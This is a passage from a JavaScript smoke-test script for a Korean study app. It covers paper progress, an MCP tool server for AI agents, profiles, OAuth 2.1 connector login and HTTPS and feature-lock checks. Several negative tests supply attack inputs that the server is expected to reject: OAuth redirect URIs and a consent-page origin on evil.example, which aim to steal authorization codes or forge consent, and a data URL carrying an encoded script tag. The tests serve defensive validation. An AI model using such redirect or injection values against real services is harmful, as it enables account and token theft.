  r = await call("a", "PUT", "/papers/note", { paper: "yolov10", text: "NMS 없이 학습 때만 여러 상자" }, D); ok(r.status === 200, "papers: note saved");
  r = await call("b", "GET", "/papers/progress", null, D); ok(mine(r.data).notes.yolov10?.startsWith("NMS"), "papers: friend sees my note");
  r = await call("b", "PUT", "/papers/note", { paper: "yolov10", text: "x".repeat(301) }, D); ok(r.status === 400, "papers: note too long → 400");
  r = await call("a", "POST", "/papers/explain", { paper: "yolov10", text: "짧아요" }, D); ok(r.status === 400, "papers: explain too short → 400");
  // 옵시디언 토큰
  r = await call("a", "POST", "/papers/obsidian", null, D);
  const tok = (r.data.url || "").split("#t=")[1];
  ok(r.status === 200 && tok && r.data.markdown.includes("<iframe"), "papers: obsidian note with token");
  r = await call("x", "GET", "/papers/t/" + tok, null, D); ok(r.status === 200 && r.data.me && mine(r.data)?.checks.yolov10?.read, "papers: token reads progress without login");
  r = await call("x", "PUT", "/papers/t/" + tok + "/check", { paper: "bytetrack", step: "read", done: true }, D); ok(r.status === 200 && mine(r.data).checks.bytetrack?.read, "papers: token can check own step");
  r = await call("a", "POST", "/papers/obsidian", null, D);
  r = await call("x", "GET", "/papers/t/" + tok, null, D); ok(r.status === 404, "papers: old token revoked after re-issue");
  r = await call("x", "GET", "/papers/t/short", null, D); ok(r.status === 404, "papers: malformed token → 404");
  // 끝난 뒤 (10-06)
  const E = { "x-papers-now": "2026-10-06" };
  r = await call("a", "PUT", "/papers/check", { paper: "sam", step: "read", done: true }, E); ok(r.status === 410, "papers: writes closed after 10-05 → 410");
  r = await call("a", "GET", "/papers/progress", null, E); ok(r.status === 200 && r.data.ended === true, "papers: progress still readable, ended flag");
  r = await call("a", "PUT", "/papers/check", { paper: "yolov10", step: "read", done: false }, D); ok(r.status === 200 && !mine(r.data).checks.yolov10?.read, "papers: uncheck");
  if (aiReal()) { // 진짜 AI 답 (full 단계만)
    { // 스트리밍(SSE): delta 가 여러 번 오고 end 로 끝나요
      const res = await fetch(BASE + "/api/papers/ask", { method: "POST", headers: { "content-type": "application/json", "x-trio": "1", cookie: jar.a, ...D }, body: JSON.stringify({ paper: "yolov10", messages: [{ role: "user", content: "IoU 가 뭐예요? 한 문장으로" }] }) });
      const raw = await res.text(), evs = raw.split("\n\n").filter((x) => x.startsWith("data: ")).map((x) => JSON.parse(x.slice(6)));
      const end = evs.find((e) => e.type === "end");
      ok(res.headers.get("content-type")?.includes("text/event-stream") && evs.filter((e) => e.type === "delta").length > 1 && end?.text?.length > 0, `papers ask stream: ${evs.length} events → ${(end?.text || evs.find((e) => e.type === "error")?.message || "").replace(/\s+/g, " ").slice(0, 50)}`);
    }
    r = await call("a", "POST", "/papers/ask?stream=0", { paper: "yolov10", messages: [{ role: "user", content: "NMS 가 뭐예요? 한 문장으로" }] }, D);
    ok(r.status === 200 && r.data.text?.length > 0, "papers ask: " + (r.data.text || r.data.error || "").replace(/\s+/g, " ").slice(0, 60));
    r = await call("a", "POST", "/papers/explain", { paper: "yolov10", text: "YOLOv10은 겹치는 상자를 지우는 NMS 후처리 때문에 배포가 느려지는 문제를 풀었어요. 학습 때는 한 물체에 여러 예측을 연결하는 one-to-many 헤드와 하나만 연결하는 one-to-one 헤드를 같이 학습하고, 두 헤드의 매칭 기준을 맞춰요. 추론 때는 one-to-one 헤드만 써서 NMS 가 필요 없어요. COCO 에서 비슷한 정확도로 지연이 줄었어요. 우리 RKNN 보드에서는 CPU 후처리가 줄어들어 좋아요." }, D);
    ok(r.status === 200 && r.data.score >= 50, "papers explain: good answer scores ≥ 50 → " + (r.data.score ?? r.data.error));
  }
  // 노트의 '📄 논문 공부' 구역: 10-05 까지는 그대로, 10-06 에 뿌리 · 넣어 준 페이지 · 그 아래 직접 만든 페이지까지 지우고 영어 구역은 남겨요
  r = await call("a", "POST", "/notes", { title: "t 논문 뿌리 " + tag, body: "<!-- papers:board -->\n" }); const pr = r.data.note.id;
  r = await call("a", "POST", "/notes", { title: "t 영어 뿌리 " + tag, body: "#영어\n" }); const er = r.data.note.id;
  d1(`INSERT INTO study_seed_notes (note_id, user_id, kind, created_at) VALUES ('${pr}', '${aId}', 'papers', 1), ('${er}', '${aId}', 'english', 1)`);
  r = await call("a", "POST", "/notes", { title: "t 내가 만든 하위 " + tag, body: "메모", parent_id: pr }); const kid = r.data.note.id;
  r = await call("a", "POST", "/papers/cleanup", null, D); ok(r.status === 200 && r.data.deleted === 0, "papers notes: kept during sprint");
  r = await call("a", "POST", "/papers/cleanup", null, E); ok(r.status === 200 && r.data.deleted >= 2, "papers notes: cleanup after 10-05 deletes " + r.data.deleted);
  r = await call("a", "GET", "/notes/" + pr); ok(r.status === 404, "papers notes: root gone");
  r = await call("a", "GET", "/notes/" + kid); ok(r.status === 404, "papers notes: child page gone too");
  r = await call("a", "GET", "/notes/" + er); ok(r.status === 200, "papers notes: english zone untouched");
  await call("a", "DELETE", "/notes/" + er);
  execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--command", "DELETE FROM paper_checks; DELETE FROM paper_notes; DELETE FROM paper_tokens;"], { stdio: "ignore" });
});

// ---------- MCP (/mcp) ----------
await section("mcp", async () => {
  const tok = (name) => execFileSync("node", ["scripts/mcp-token.mjs", "t_a" + tag, name], { encoding: "utf8" }).match(/Bearer ([A-Za-z0-9_-]+)/)[1];
  const TA = tok("smoke-a"), TB = tok("smoke-b");
  const mcp = async (t, method, params, id = 1) => {
    const res = await fetch(BASE + "/mcp", { method: "POST", headers: { "content-type": "application/json", ...(t ? { authorization: "Bearer " + t } : {}) }, body: JSON.stringify({ jsonrpc: "2.0", id, method, params }) });
    return { status: res.status, data: await res.json().catch(() => null) };
  };
  const tool = async (t, name, args = {}) => { const r = await mcp(t, "tools/call", { name, arguments: args }); return { err: !!r.data?.result?.isError, text: r.data?.result?.content?.[0]?.text || "" }; };
  r = await mcp(null, "initialize", {}); ok(r.status === 401, "mcp: no token → 401");
  r = await mcp("x".repeat(43), "initialize", {}); ok(r.status === 401, "mcp: wrong token → 401");
  r = await mcp(TA, "initialize", { protocolVersion: "2025-03-26", capabilities: {}, clientInfo: { name: "smoke", version: "1" } });
  ok(r.data?.result?.protocolVersion === "2025-03-26" && r.data.result.serverInfo?.name === "swx2", "mcp: initialize echoes supported protocol");
  { const res = await fetch(BASE + "/mcp", { method: "POST", headers: { "content-type": "application/json", authorization: "Bearer " + TA }, body: JSON.stringify({ jsonrpc: "2.0", method: "notifications/initialized" }) }); ok(res.status === 202, "mcp: notification → 202"); }
  r = await mcp(TA, "tools/list"); ok(r.data?.result?.tools?.length >= 14 && r.data.result.tools.every((t) => t.inputSchema?.type === "object"), "mcp: tools/list with schemas");
  r = await mcp(TA, "nope/method"); ok(r.data?.error?.code === -32601, "mcp: unknown method → -32601");
  let t = await tool(TA, "whoami"); ok(t.text.includes("smoke-a") && t.text.includes("테스트A"), "mcp: whoami knows user + agent");
  t = await tool(TA, "paper_read", { paper: "YOLOv10", part: "deep" }); ok(!t.err && t.text.includes("목차"), "mcp: paper_read deep toc");
  t = await tool(TA, "paper_read", { paper: "nope" }); ok(t.err, "mcp: unknown paper → isError");
  t = await tool(TA, "task_add", { title: "스모크 작업", assignee: "smoke-b" }); const tid = (t.text.match(/\[([0-9a-f]{8})\]/) || [])[1]; ok(!!tid, "mcp: task_add");
  t = await tool(TB, "task_claim", { id: tid }); ok(!t.err, "mcp: other agent claims");
  t = await tool(TA, "task_claim", { id: tid }); ok(t.err && t.text.includes("smoke-b"), "mcp: claimed task is protected");
  t = await tool(TA, "task_update", { id: tid, note: "메모만" }); ok(!t.err, "mcp: others can still leave a note");
  t = await tool(TB, "task_update", { id: tid, status: "done", result: "끝" }); ok(!t.err, "mcp: owner finishes");
  t = await tool(TA, "task_get", { id: tid }); ok(t.text.includes("smoke-b: 맡음") && t.text.includes("smoke-a: 메모만") && t.text.includes("done"), "mcp: log records who did what");
  // 계획 고치기 · 끝내기 · 지우기 (2026-11-20 — ChatGPT 로 연결한 친구가 "지우기는 직접 해야 한다"고 했어요)
  {
    const tl = (await mcp(TA, "tools/list")).data?.result?.tools || [], del = tl.find((x) => x.name === "plan_delete"), upd = tl.find((x) => x.name === "plan_update");
    ok(del?.annotations?.destructiveHint === true && upd?.annotations?.destructiveHint === false, "mcp: plan_delete marked destructive, plan_update not");
    const day = new Date(Date.now() + 9 * 3600e3).toISOString().slice(0, 10), next = new Date(Date.now() + 9 * 3600e3 + 864e5).toISOString().slice(0, 10);
    t = await tool(TA, "plan_add", { text: "mcp 계획 " + tag, start: "07:10", mins: 20 }); ok(!t.err, "mcp: plan_add");
    t = await tool(TA, "plans_list", {}); const pid = ((t.text.split("\n").find((l) => l.includes("mcp 계획 " + tag)) || "").match(/\[([0-9a-f-]{8})\]/) || [])[1];
    ok(!!pid, "mcp: plans_list shows [id]");
    t = await tool(TA, "plan_update", { id: pid, done: true }); const l1 = (await tool(TA, "plans_list", {})).text.split("\n").find((l) => l.includes(pid)) || "";
    ok(!t.err && l1.startsWith("- [x]"), "mcp: plan_update done → [x]");
    t = await tool(TA, "plan_update", { id: pid, text: "mcp 고친 계획 " + tag, start: "07:40" }); const l2 = (await tool(TA, "plans_list", {})).text.split("\n").find((l) => l.includes(pid)) || "";
    ok(!t.err && l2.includes("07:40") && l2.includes("mcp 고친 계획 " + tag), "mcp: plan_update text + start");
    t = await tool(TA, "plan_update", { id: pid }); ok(t.err, "mcp: plan_update with nothing to change → isError");
    t = await tool(TA, "plan_update", { id: "zzzzzzzz" }); ok(t.err && t.text.includes("없어요"), "mcp: unknown plan id → isError");
    t = await tool(TA, "plan_update", { id: pid, move_to: next }); const moved = (await tool(TA, "plans_list", { day: next })).text.includes(pid);
    ok(!t.err && moved && !(await tool(TA, "plans_list", {})).text.includes(pid), "mcp: plan_update move_to another day");
    t = await tool(TA, "plan_delete", { id: pid }); ok(t.err, "mcp: plan_delete looks on today by default (moved plan → isError)");
    t = await tool(TA, "plan_delete", { id: pid, day: next }); ok(!t.err && !(await tool(TA, "plans_list", { day: next })).text.includes(pid), "mcp: plan_delete with day");
  }
  t = await tool(TA, "note_write", { title: "t mcp 노트 " + tag, body: "첫 줄", mode: "create" }); ok(!t.err, "mcp: note create");
  t = await tool(TB, "note_write", { title: "t mcp 노트 " + tag, body: "둘째 줄" }); t = await tool(TA, "note_read", { title: "t mcp 노트 " + tag });
  ok(t.text.includes("첫 줄") && t.text.includes("둘째 줄") && t.text.includes("smoke-b"), "mcp: append keeps body + signs agent");
  t = await tool(TA, "note_write", { title: "t mcp 노트 " + tag, body: "x", mode: "create" }); ok(t.err, "mcp: create on existing title → isError");
  { // 옮기기: 있는 노트에 parent_title + 빈 body → 상위만 바뀌고 본문은 그대로
    await tool(TA, "note_write", { title: "t mcp 상위 " + tag, body: "상위", mode: "create" });
    t = await tool(TA, "note_write", { title: "t mcp 노트 " + tag, body: "", parent_title: "t mcp 상위 " + tag }); ok(!t.err && /옮겼어요/.test(t.text || ""), "mcp: note move under a parent");
    t = await tool(TA, "note_read", { title: "t mcp 상위 " + tag }); ok(/하위 t mcp 노트/.test(t.text || ""), "mcp: moved note is a child of the parent");
    t = await tool(TA, "note_write", { title: "t mcp 노트 " + tag, body: "", parent_title: "없는 상위 " + tag }); ok(t.err, "mcp: move to a missing parent → isError");
    t = await tool(TA, "note_write", { title: "t mcp 노트 " + tag, body: "" }); ok(t.err, "mcp: empty body without parent → isError");
  }
  execFileSync("node", ["scripts/mcp-token.mjs", "t_a" + tag, "smoke-b", "--revoke"], { stdio: "ignore" });
  r = await mcp(TB, "tools/list"); ok(r.status === 401, "mcp: revoked token → 401");
  // 웹 화면에서 각자 토큰 받기 (친구들도)
  r = await call("b", "POST", "/mcp/tokens", { name: "Bad Name!" }); ok(r.status === 400, "mcp tokens: bad name → 400");
  r = await call("b", "POST", "/mcp/tokens", { name: "b-laptop" }); const TBB = r.data?.token;
  ok(r.status === 201 && TBB?.length >= 40 && r.data.url.endsWith("/mcp"), "mcp tokens: friend creates own token");
  r = await call("b", "GET", "/mcp/tokens"); ok(r.data.tokens.some((t) => t.agent === "b-laptop") && !JSON.stringify(r.data).includes(TBB), "mcp tokens: list never shows the secret");
  r = await call("a", "GET", "/mcp/tokens"); ok(!r.data.tokens.some((t) => t.agent === "b-laptop"), "mcp tokens: list is per user");
  t = await tool(TBB, "whoami"); ok(t.text.includes("테스트B") && t.text.includes("b-laptop"), "mcp tokens: friend token acts as friend");
  r = await call("b", "DELETE", "/mcp/tokens/b-laptop"); ok(r.data?.removed === true, "mcp tokens: revoke");
  r = await mcp(TBB, "tools/list"); ok(r.status === 401, "mcp tokens: revoked from web → 401");
});

// ---------- 프로필 바꾸기 ----------
await section("profile", async () => {
  r = await call("a", "PATCH", "/me", { display_name: "테스트A2", bio: "  논문   16편  ", day_goal: 300 });
  ok(r.status === 200 && r.data.user.display_name === "테스트A2" && r.data.user.bio === "논문 16편" && r.data.user.day_goal === 300, "profile: name + bio (tidied) + goal saved");
  r = await call("b", "GET", "/users"); ok(r.data.users.some((u) => u.display_name === "테스트A2" && u.bio === "논문 16편"), "profile: friends see new name + bio");
  r = await call("a", "PATCH", "/me", { bio: "x".repeat(41) }); ok(r.status === 400, "profile: bio over 40 → 400");
  r = await call("a", "PATCH", "/me", { display_name: "x".repeat(13) }); ok(r.status === 400, "profile: name over 12 → 400");
  r = await call("a", "PATCH", "/me", { display_name: "테스트A", bio: "" }); ok(r.data.user.bio === null, "profile: empty bio clears");
  r = await call("a", "GET", "/me"); ok(r.data.user.display_name === "테스트A" && "bio" in r.data.user, "profile: /me returns bio");
  // 프로필 사진: 앱이 줄여 보낸 data URL 만, 80KB 까지, null 로 지우기
  const PIC = "data:image/jpeg;base64," + Buffer.from("x".repeat(600)).toString("base64");
  // 목록 · /me 에는 사진 대신 버전 주소(/api/avatar/<id>?v=…)가 와요 — 사진 자체는 그 주소로 (hygiene 구역이 캐시 · 권한을 봐요)
  const AV = /^\/api\/avatar\/[A-Za-z0-9_-]+\?v=[A-Za-z0-9._-]+$/;
  r = await call("a", "PATCH", "/me", { avatar: PIC }); const picUrl = r.data?.user?.avatar; ok(r.status === 200 && AV.test(picUrl || ""), "profile: photo saved (answer has its versioned URL)");
  r = await call("b", "GET", "/users"); ok(r.data.users.some((u) => u.display_name === "테스트A" && u.avatar === picUrl), "profile: friends get the photo URL");
  r = await call("a", "GET", "/me"); ok(r.data.user.avatar === picUrl, "profile: /me returns the same photo URL");
  r = await call("a", "PATCH", "/me", { avatar: "https://evil.example/x.jpg" }); ok(r.status === 400, "profile: non-data-URL photo → 400");
  r = await call("a", "PATCH", "/me", { avatar: "data:text/html;base64,PHNjcmlwdD4=" }); ok(r.status === 400, "profile: non-image data URL → 400");
  r = await call("a", "PATCH", "/me", { avatar: "data:image/jpeg;base64," + "A".repeat(80_001) }); ok(r.status === 400, "profile: photo over 80KB → 400");
  r = await call("a", "PATCH", "/me", { display_name: "테스트A" }); ok(r.data.user.avatar === picUrl, "profile: other edits keep the photo");
  r = await call("a", "PATCH", "/me", { avatar: null }); ok(r.status === 200 && r.data.user.avatar === null, "profile: null removes photo");
});

// ---------- 홈: 오늘의 다짐(셋이 봐요) · 메모장(나만) ----------
await section("home", async () => {
  const aId = (await call("a", "GET", "/me")).data.user.id;
  r = await call("a", "PUT", "/home/pledge", { text: "  논문   2편 끝내고 잔다  " }); ok(r.status === 200 && r.data.text === "논문 2편 끝내고 잔다", "pad: pledge saved (spaces tidied)");
  r = await call("b", "GET", "/home/pad"); ok(r.data.pledges.some((p) => p.user_id === aId && p.body === "논문 2편 끝내고 잔다"), "pad: friend sees my pledge");
  r = await call("a", "PUT", "/home/pledge", { text: "x".repeat(121) }); ok(r.status === 400, "pad: pledge over 120 chars → 400");
  r = await call("a", "PUT", "/home/memo", { text: "나만 보는 메모" }); ok(r.status === 200 && r.data.saved_at > 0, "pad: memo saved");
  r = await call("a", "GET", "/home/pad"); ok(r.data.memo === "나만 보는 메모" && r.data.streak >= 1, "pad: memo + streak back");
  r = await call("b", "GET", "/home/pad"); ok(r.data.memo !== "나만 보는 메모", "pad: friend can't read my memo");
  r = await call("a", "PUT", "/home/memo", { text: 5 }); ok(r.status === 400, "pad: memo must be text");
  r = await call("a", "PUT", "/home/pledge", { text: "" }); r = await call("b", "GET", "/home/pad"); ok(!r.data.pledges.some((p) => p.user_id === aId), "pad: empty pledge removes it");
});

// ---------- OAuth 2.1 (ChatGPT · claude.ai 커넥터) ----------
await section("oauth", async () => {
  const { createHash, randomBytes } = await import("node:crypto");
  const USER = "t_b" + tag, PASS = "";
  const b64 = (b) => b.toString("base64url");

  // 1) 발견
  let r = await fetch(BASE + "/mcp", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "initialize", params: {} }) });
  const wa = r.headers.get("www-authenticate") || ""; ok(r.status === 401 && /resource_metadata="([^"]+)"/.test(wa), "oauth: 401 + WWW-Authenticate resource_metadata");
  const prm = await (await fetch(wa.match(/resource_metadata="([^"]+)"/)[1])).json(); ok(prm.resource === BASE + "/mcp" && prm.authorization_servers?.[0] === BASE, "oauth: protected resource metadata");
  const as = await (await fetch(prm.authorization_servers[0] + "/.well-known/oauth-authorization-server")).json(); ok(as.code_challenge_methods_supported.includes("S256") && as.registration_endpoint, "oauth: authorization server metadata");
  // 2) 등록
  const REDIRECT = "https://chatgpt.com/connector_platform_oauth_redirect";
  r = await fetch(as.registration_endpoint, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ client_name: "ChatGPT", redirect_uris: [REDIRECT], token_endpoint_auth_method: "client_secret_post", grant_types: ["authorization_code", "refresh_token"] }) });
  const cl = await r.json(); ok(r.status === 201 && cl.client_id && cl.client_secret, "oauth: dynamic client registration");
  r = await fetch(as.registration_endpoint, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ client_name: "evil", redirect_uris: ["http://evil.example/cb"] }) }); ok(r.status === 400, "oauth: register rejects non-https redirect");
  // 3) 로그인 · 허용 (브라우저 흉내)
  const verifier = b64(randomBytes(32)), challenge = b64(createHash("sha256").update(verifier).digest());
  const params = { response_type: "code", client_id: cl.client_id, redirect_uri: REDIRECT, state: "st123", code_challenge: challenge, code_challenge_method: "S256", scope: "mcp", resource: BASE + "/mcp" };
  r = await fetch(as.authorization_endpoint + "?" + new URLSearchParams(params), { redirect: "manual" }); const h1 = await r.text();
  ok(r.status === 200 && h1.includes("로그인") && r.headers.get("x-frame-options") === "DENY", "oauth: authorize shows login page (no framing)");
  r = await fetch(as.authorization_endpoint + "?" + new URLSearchParams({ ...params, redirect_uri: "https://evil.example/cb" }), { redirect: "manual" }); ok(r.status === 400, "oauth: authorize rejects unregistered redirect");
  r = await fetch(as.authorization_endpoint, { method: "POST", redirect: "manual", headers: { "content-type": "application/x-www-form-urlencoded", origin: BASE }, body: new URLSearchParams({ ...params, action: "login", username: USER, password: PASS }) });
  const cookie = (r.headers.get("set-cookie") || "").split(";")[0]; const h2 = await r.text();
  ok(r.status === 200 && h2.includes("허용") && cookie.startsWith("trio_session="), "oauth: login → consent page + session cookie");
  r = await fetch(as.authorization_endpoint, { method: "POST", redirect: "manual", headers: { "content-type": "application/x-www-form-urlencoded", origin: "https://evil.example", cookie }, body: new URLSearchParams({ ...params, action: "allow" }) });
  ok(r.status === 403, "oauth: allow from another site → 403");
  r = await fetch(as.authorization_endpoint, { method: "POST", redirect: "manual", headers: { "content-type": "application/x-www-form-urlencoded", origin: BASE, cookie }, body: new URLSearchParams({ ...params, action: "allow" }) });
  const loc = new URL(r.headers.get("location")); const code = loc.searchParams.get("code");
  ok(r.status === 302 && loc.origin + loc.pathname === REDIRECT && loc.searchParams.get("state") === "st123" && code, "oauth: allow → redirect with code + state");
  // 4) 토큰
  const tok = (b) => fetch(as.token_endpoint, { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: new URLSearchParams({ client_id: cl.client_id, client_secret: cl.client_secret, ...b }) }).then(async (x) => ({ s: x.status, d: await x.json() }));
  let t = await tok({ grant_type: "authorization_code", code, redirect_uri: REDIRECT, code_verifier: "wrong" + verifier }); ok(t.s === 400 && t.d.error === "invalid_grant", "oauth: wrong PKCE verifier rejected");
  // (틀린 verifier 시도로 코드가 이미 쓰였으므로) 새 코드 받기
  r = await fetch(as.authorization_endpoint, { method: "POST", redirect: "manual", headers: { "content-type": "application/x-www-form-urlencoded", origin: BASE, cookie }, body: new URLSearchParams({ ...params, action: "allow" }) });
  const code2 = new URL(r.headers.get("location")).searchParams.get("code");
  t = await tok({ grant_type: "authorization_code", code: code2, redirect_uri: REDIRECT, code_verifier: verifier }); ok(t.s === 200 && t.d.access_token && t.d.refresh_token && t.d.token_type === "Bearer", "oauth: code + PKCE → tokens");
  const T1 = t.d;
  let t2 = await tok({ grant_type: "authorization_code", code: code2, redirect_uri: REDIRECT, code_verifier: verifier }); ok(t2.s === 400, "oauth: code replay rejected");
  r = await fetch(BASE + "/mcp", { method: "POST", headers: { "content-type": "application/json", authorization: "Bearer " + T1.access_token }, body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }) });
  ok(r.status === 401, "oauth: code replay also revokes tokens from that code");
  // 다시 정상 흐름
  r = await fetch(as.authorization_endpoint, { method: "POST", redirect: "manual", headers: { "content-type": "application/x-www-form-urlencoded", origin: BASE, cookie }, body: new URLSearchParams({ ...params, action: "allow" }) });
  t = await tok({ grant_type: "authorization_code", code: new URL(r.headers.get("location")).searchParams.get("code"), redirect_uri: REDIRECT, code_verifier: verifier }); const T = t.d;
  r = await fetch(BASE + "/mcp", { method: "POST", headers: { "content-type": "application/json", authorization: "Bearer " + T.access_token }, body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/call", params: { name: "whoami", arguments: {} } }) });
  const who = (await r.json()).result?.content?.[0]?.text || ""; ok(r.status === 200 && who.includes("@" + USER) && who.includes("chatgpt"), "oauth: OAuth token works on /mcp as the user (agent=chatgpt)");
  t = await tok({ grant_type: "refresh_token", refresh_token: T.refresh_token }); ok(t.s === 200 && t.d.access_token !== T.access_token, "oauth: refresh → new tokens");
  t2 = await tok({ grant_type: "refresh_token", refresh_token: T.refresh_token }); ok(t2.s === 400, "oauth: old refresh token rejected (rotation)");
  r = await fetch(BASE + "/mcp", { method: "POST", headers: { "content-type": "application/json", authorization: "Bearer " + T.access_token }, body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }) }); ok(r.status === 401, "oauth: old access token dead after refresh");
  r = await fetch(as.token_endpoint, { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: new URLSearchParams({ grant_type: "refresh_token", refresh_token: t.d.refresh_token, client_id: cl.client_id, client_secret: "nope" }) }); ok(r.status === 401, "oauth: wrong client secret → 401");
  // 앱에서 끊기
  r = await fetch(BASE + "/api/mcp/tokens", { headers: { cookie } }); const list = await r.json(); ok(list.oauth?.some((o) => o.client_name === "ChatGPT"), "oauth: grant listed in MCP panel API");
  r = await fetch(BASE + "/api/mcp/oauth/" + cl.client_id, { method: "DELETE", headers: { cookie, "x-trio": "1" } }); ok((await r.json()).removed, "oauth: revoke from app");
  r = await fetch(BASE + "/mcp", { method: "POST", headers: { "content-type": "application/json", authorization: "Bearer " + t.d.access_token }, body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }) }); ok(r.status === 401, "oauth: revoked grant → 401");
  
});

// ---------- 보안 (서버): /pf CSP · MCP 기능 잠금 · OAuth 기능 잠금 · 로그인 잠금은 (아이디, IP) 마다 ----------
// http → https · HSTS · 첫 화면을 Worker 로 거쳐도 _headers 가 그대로 (src/lib/https.js). 배포 주소인 척은 Host 헤더로 (fetch 는 Host 를 못 바꿔서 node:http)
await section("https", async () => {
  const { request } = await import("node:http"), { readFileSync } = await import("node:fs");
  const send = (path, headers = {}, method = "GET") => new Promise((done, no) => {
    const q = request(BASE + path, { method, headers: { connection: "close", ...headers } }, (res) => { let t = ""; res.on("data", (d) => (t += d)); res.on("end", () => done({ status: res.statusCode, h: res.headers, raw: res.rawHeaders.filter((_, i) => i % 2 === 0).map((x) => x.toLowerCase()), body: t })); });
    q.on("error", no); q.end();
  });
  const far = { host: "swx2.example.workers.dev" };
  // wrangler dev 는 Location 안의 우리 주소를 자기 주소(http)로 되돌려 써요 (ProxyWorker rewriteUrlRelatedHeaders) → https 인지는 scripts/https.test.mjs 가, 여기서는 길 · 쿼리만
  for (const m of ["GET", "HEAD"]) for (const p of ["/?a=1&b=%20x", "/index.html?c=2"]) { const x = await send(p, far, m); ok(x.status === 301 && new URL(x.h.location).pathname + new URL(x.h.location).search === p, `https: ${m} http ${p} → 301 same path (${x.h.location})`); }
  for (const [m, p, extra] of [["GET", "/api/me"], ["POST", "/api/auth/login"], ["GET", "/api/v1/plans/today"], ["POST", "/mcp"], ["GET", "/oauth/authorize"], ["GET", "/.well-known/oauth-authorization-server"], ["GET", "/pf/a/index.html"], ["GET", "/px/a/b"], ["GET", "/api/room/ws", { connection: "Upgrade", upgrade: "websocket", "sec-websocket-version": "13", "sec-websocket-key": "dGhlIHNhbXBsZSBub25jZQ==" }]]) {
    const x = await send(p, { ...far, ...extra }, m); let j = null; try { j = JSON.parse(x.body); } catch {}
    ok(x.status === 403 && j?.code === "https_required" && !x.h.location, `https: ${m} http ${p} refused (${x.status})`);
  }
  for (const host of ["localhost:8787", "192.168.0.12:8787"]) { const a = await send("/", { host }), b = await send("/api/me", { host }); ok(a.status === 200 && a.body.includes('id="app"') && b.status === 401 && !b.h["strict-transport-security"], `https: http://${host} still open (${a.status} · ${b.status})`); }
  // public/_headers 의 /* 묶음이 어느 화면이든 꼭 한 번씩
  const block = readFileSync(new URL("../public/_headers", import.meta.url), "utf8").split(/^\/\*$/m)[1].split("\n").map((l) => /^\s+([\w-]+):\s*(.+)$/.exec(l)).filter(Boolean).map((m) => [m[1].toLowerCase(), m[2].trim()]);
  const tag0 = (await send("/")).h.etag;
  for (const [p, h, want] of [["/", {}, 200], ["/", { "if-none-match": tag0 }, 304], ["/index.html", {}, 307], ["/papers/easy", {}, 200], ["/js/app.js", {}, 200], ["/no-such-screen", {}, 200]]) {
    const x = await send(p, h), bad = block.filter(([k, v]) => x.h[k] !== v || x.raw.filter((y) => y === k).length !== 1).map(([k]) => k);
    ok(x.status === want && block.length >= 6 && !bad.length && !x.h["content-security-policy-report-only"], `https: ${p} ${want} has each _headers value once${bad.length ? " — " + bad.join(", ") : ""}`);
  }
  const first = await send("/"), other = await send("/no-such-screen");
  ok(first.h.etag === other.h.etag && first.h["cache-control"] === other.h["cache-control"] && first.body === other.body && !!first.h.etag, `https: the first screen through the Worker keeps ETag and cache headers (${first.h["cache-control"]})`);
});
await section("security", async () => {
  const mu = "t_sm" + tag, nu = "t_sn" + tag, ku = "t_sk" + tag;
  try {
    // 1) 페이지 파일 CSP: fetch · XHR 은 우리 서버로만 (connect-src)
    r = await call("a", "POST", "/pages", { title: "보안 검사", files: { "index.html": "<p>x</p>" } });
    const pg = r.data?.page?.id;
    const pf = await fetch(BASE + "/pf/" + pg + "/index.html", { headers: { cookie: jar.a } }), csp = pf.headers.get("content-security-policy") || "";
    ok(pf.status === 200 && new RegExp("connect-src " + BASE.replace(/[.*+?^${}()|[\]\\]/g, "\\$&") + " blob: data:").test(csp) && !/connect-src[^;]*\*/.test(csp), `pages: /pf CSP limits connect-src to this origin (${csp.split(";").find((x) => x.includes("connect-src"))?.trim() || "none"})`);
    if (pg) await call("a", "DELETE", "/pages/" + pg);

    // 2) MCP: mcp 기능이 없으면 /mcp 자체가 막히고, mcp 만 있는 사람은 잠긴 기능(pages) 도구가 막혀요 (웹과 같은 gate)
    for (const u of [mu, nu]) execFileSync("node", ["scripts/add-user.mjs", u, "보안", "password1", "--team=swx2"], { stdio: "ignore" });
    d1(`INSERT INTO user_features (user_id, feature, at) SELECT id, 'mcp', 0 FROM users WHERE username = '${mu}'`);
    const tok = (u) => execFileSync("node", ["scripts/mcp-token.mjs", u, "smoke-sec"], { encoding: "utf8" }).match(/Bearer ([A-Za-z0-9_-]+)/)[1];
    const mcp = async (t, method, params) => { const res = await fetch(BASE + "/mcp", { method: "POST", headers: { "content-type": "application/json", authorization: "Bearer " + t }, body: JSON.stringify({ jsonrpc: "2.0", id: 1, method, params }) }); return { status: res.status, data: await res.json().catch(() => null) }; };
    const TM = tok(mu), TN = tok(nu);
    r = await mcp(TN, "tools/call", { name: "whoami", arguments: {} });
    ok(r.status === 403 && r.data?.error?.code === -32003, `mcp: user without the mcp feature is refused (${r.status} ${r.data?.error?.code ?? ""})`);
    r = await mcp(TM, "tools/call", { name: "page_write", arguments: { title: "몰래", code: "<!doctype html><html><body>x</body></html>" } });
    const pw = r.data?.result;
    ok(pw?.isError === true && /잠겨/.test(pw.content?.[0]?.text || ""), `mcp: page_write without the pages feature → locked like the web (${(pw?.content?.[0]?.text || "").slice(0, 60)})`);
    r = await mcp(TM, "tools/call", { name: "whoami", arguments: {} });
    ok(r.status === 200 && !r.data?.result?.isError, "mcp: user with the mcp feature still works");
    ok(!d1(`SELECT 1 FROM user_pages p JOIN users u ON u.id = p.user_id WHERE u.username = '${mu}'`).length, "mcp: no page was created through the locked tool");

    // 3) OAuth 허용 화면: mcp 기능이 없으면 403
    const as = await (await fetch(BASE + "/.well-known/oauth-authorization-server")).json();
    const cl = await (await fetch(as.registration_endpoint, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ client_name: "SecTest", redirect_uris: ["https://chatgpt.com/sec-cb"], token_endpoint_auth_method: "none" }) })).json();
    await call("n", "POST", "/auth/login", { username: nu });
